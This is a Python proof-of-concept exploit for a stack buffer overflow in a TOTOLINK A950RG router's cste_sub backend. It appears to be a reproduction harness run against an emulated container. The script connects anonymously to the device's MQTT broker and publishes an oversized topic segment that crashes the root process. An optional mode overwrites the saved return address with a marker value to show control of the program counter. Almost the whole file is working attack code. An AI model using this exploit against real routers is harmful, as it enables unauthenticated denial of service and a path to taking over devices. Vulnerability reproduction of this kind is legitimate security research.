#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-150795 -- TOTOLINK A950RG cste_sub stack buffer overflow (DoS).

Target: TOTOLINK A950RG V4.1.2cu.5268_B20221104, /bin/cste_sub (MIPS32 LE,
uClibc 0.9.33), subscribed to `totolink/router/#` on the local broker
cs_broker (mosquitto 1.4.8, taken from the firmware rootfs).

The bug: mqtt_process_publish_msg() copies the LAST PATH SEGMENT of the MQTT
topic into a 64-byte stack buffer with strcpy() (function 0x402cc4:
memset(sp+0x18, 0, 0x40) then helper 0x402c28 -> strcpy 0x4016b0 at 0x402c80).
No length check, no canary, executable stack.

Chain:  anonymous MQTT PUBLISH -> cs_broker :1883 -> cste_sub callback ->
        strcpy(64B stack buffer, topic last segment) -> overwrites saved ra
        (segment offset 84, verified by marker test) -> SIGSEGV.

This PoC does two things:
  1. unauthenticated connection to the broker (CONNACK rc=0) -- no credentials
  2. publishes a topic whose last segment is 300 'A's; the root backend
     cste_sub crashes (SIGSEGV, PC = 0x41414140) and is restarted by the
     container's mon.sh-equivalent loop.

Usage:
    python3 poc/cve_2026_150795.py --target 127.0.0.1 --port 11883 \
        [--container a950rg] [--core-dir evidence/cores] [--marker]

Exit code 0 only on PASS.  Last line: REPRO_VERDICT: PASS|FAIL <evidence>.
"""
import argparse
import glob
import os
import socket
import struct
import subprocess
import sys
import time

PREFIX = b"totolink/router/"
BODY = b'{"topicurl":"setting/loginAuth"}'
SEG_LEN = 300


def enc_rem(n):
    out = bytearray()
    while True:
        d = n % 128
        n //= 128
        if n:
            out.append(d | 0x80)
        else:
            out.append(d)
            break
    return bytes(out)


def mqtt_connect(host, port, client_id, timeout=5.0):
    s = socket.create_connection((host, port), timeout)
    s.settimeout(timeout)
    var = b"\x00\x04MQTT\x04\x02\x00\x3c" + struct.pack(">H", len(client_id)) + client_id
    s.sendall(b"\x10" + enc_rem(len(var)) + var)
    r = s.recv(4)
    rc = r[3] if len(r) > 3 else -1
    return s, r, rc


def mqtt_publish(sock, topic, body):
    vh = struct.pack(">H", len(topic)) + topic + body
    sock.sendall(b"\x30" + enc_rem(len(vh)) + vh)


def sh(cmd, timeout=15):
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
    return r.returncode, (r.stdout or "") + (r.stderr or "")


def docker_pid(container):
    """cste_sub's PID inside the container, or ''."""
    rc, out = sh("docker exec %s pgrep -f '/bin/cste_sub' | head -1" % container)
    return out.strip().splitlines()[0].strip() if out.strip() else ""


def newest_core(core_dir):
    files = sorted(glob.glob(os.path.join(core_dir, "*.core")), key=os.path.getmtime)
    return files[-1] if files else None


def core_regs(path):
    """Read PC / RA / signo from a qemu-user core (MIPS, ELF32).

    The PRSTATUS note layout qemu uses here is the 32-bit generic one:
    signo at word 0; the 32 GPRs are words 24..55 (r0..r31 -> r31=RA at 55,
    r29=SP at 53); PC at word 58.  Verified against `gdb-multiarch` on the
    same core (gdb: ra=0x42424242 sp=0x2b2aba78 pc=0x42424242).
    """
    d = open(path, "rb").read()
    off, end = 0x654, 0x654 + 0x24c
    while off < end:
        namesz, descsz, ntype = struct.unpack_from("<III", d, off)
        off += 12
        off += (namesz + 3) & ~3
        desc = d[off:off + descsz]
        off += (descsz + 3) & ~3
        if ntype == 1 and descsz >= 64 * 4:
            w = struct.unpack_from("<%dI" % (len(desc) // 4), desc, 0)
            return {"signo": w[0], "pc": w[58], "ra": w[24 + 31], "sp": w[24 + 29],
                    "s0": w[24 + 16], "t9": w[24 + 25]}
    return None


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=11883)
    ap.add_argument("--container", default="a950rg")
    ap.add_argument("--core-dir", default="evidence/cores")
    ap.add_argument("--marker", action="store_true",
                    help="also do the RA-control test (marker 0x42424242 at offset 84)")
    ap.add_argument("--no-container", action="store_true",
                    help="pure network mode: cannot read core files")
    args = ap.parse_args()

    host, port = args.target, args.port
    # also accept --target host:port / mqtt://host:port (repro-verify.sh passes
    # the target in that form)
    if "://" in host:
        host = host.split("://", 1)[1]
    if ":" in host and not host.startswith("["):
        host, p = host.rsplit(":", 1)
        if p.isdigit():
            port = int(p)
    print("[1] anonymous MQTT connect to %s:%d" % (host, port))
    try:
        s, raw, rc = mqtt_connect(host, port, b"cve150795poc")
    except OSError as e:
        print("    connect failed: %s" % e)
        print("REPRO_VERDICT: FAIL broker not reachable: %s" % e)
        return 1
    print("    CONNACK=%s rc=%d" % (raw.hex(), rc))
    if rc != 0:
        print("REPRO_VERDICT: FAIL broker refused anonymous connection (rc=%d)" % rc)
        return 1
    print("    -> anonymous connection ACCEPTED (stock mosquitto.conf, no password_file)")

    pid_before = ""
    if not args.no_container:
        pid_before = docker_pid(args.container)
        print("[2] cste_sub PID before: %s" % (pid_before or "<not found>"))
        for f in glob.glob(os.path.join(args.core_dir, "qemu_*.core")):
            os.remove(f)

    print("[3] publish topic last segment of %d 'A's (overflow of 64B stack buffer)" % SEG_LEN)
    topic = PREFIX + b"A" * SEG_LEN
    mqtt_publish(s, topic, BODY)
    time.sleep(0.2)
    try:
        s.close()
    except Exception:
        pass
    time.sleep(1.5)

    # ---- verify ----------------------------------------------------------
    ev = []
    ok = False

    # (a) crash artifact: qemu core with SIGSEGV
    core = newest_core(args.core_dir) if not args.no_container else None
    if core:
        regs = core_regs(core)
        # keep the DoS crash core under a durable name (the marker step deletes
        # cores to isolate its own crash)
        keep = os.path.join(args.core_dir, "cve-2026-150795-dos.core")
        try:
            os.replace(core, keep)
            core = keep
        except OSError:
            pass
        ev.append("core=%s" % os.path.basename(core))
        if regs:
            ev.append("signo=%d pc=0x%08x ra=0x%08x sp=0x%08x" %
                      (regs["signo"], regs["pc"], regs["ra"], regs["sp"]))
            ok = (regs["signo"] == 11)
    else:
        ev.append("no core file in %s" % args.core_dir)

    # (b) the process was restarted by the supervision loop
    if not args.no_container:
        pid_after = docker_pid(args.container)
        ev.append("pid_before=%s pid_after=%s" % (pid_before or "?", pid_after or "?"))
        if pid_before and pid_after and pid_before != pid_after:
            ev.append("restarted=yes")
        rc, log = sh("docker logs --tail 30 %s 2>&1" % args.container)
        if "Segmentation fault" in log or "exited rc=139" in log:
            ev.append("log=Segmentation fault/rc=139")
            ok = ok or True
        if not ok and "Segmentation fault" in log:
            ok = True

    # ---- optional marker test: PC control ---------------------------------
    if args.marker:
        print("[4] marker test: 0x42424242 at segment offset 84 (saved ra slot)")
        if not args.no_container:
            for f in glob.glob(os.path.join(args.core_dir, "qemu_*.core")):
                os.remove(f)
            pid_before2 = docker_pid(args.container)
            # wait for the restarted backend to subscribe again
            for _ in range(40):
                if docker_pid(args.container):
                    break
                time.sleep(0.25)
            time.sleep(0.5)
            s2, raw2, rc2 = mqtt_connect(host, port, b"cve150795mrk")
            seg = bytearray(b"A" * 100)
            seg[84:88] = struct.pack("<I", 0x42424242)
            mqtt_publish(s2, PREFIX + bytes(seg), BODY)
            s2.close()
            time.sleep(1.2)
            c2 = newest_core(args.core_dir)
            if c2:
                keep2 = os.path.join(args.core_dir, "cve-2026-150795-marker.core")
                try:
                    os.replace(c2, keep2)
                    c2 = keep2
                except OSError:
                    pass
                r2 = core_regs(c2)
                print("    marker core pc=0x%08x ra=0x%08x" % (r2["pc"], r2["ra"]))
                ev.append("marker_pc=0x%08x" % r2["pc"])
                if r2["pc"] == 0x42424242:
                    ev.append("RA_control=yes")
                    ok = True

    verdict = "PASS" if ok else "FAIL"
    if ok:
        print("REPRO_VERDICT: PASS unauthenticated MQTT PUBLISH to totolink/router/# "
              "overflowed cste_sub's 64-byte stack buffer and crashed the root backend "
              "(%s)" % "; ".join(ev))
    else:
        print("REPRO_VERDICT: FAIL no crash artifact observed (%s)" % "; ".join(ev))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
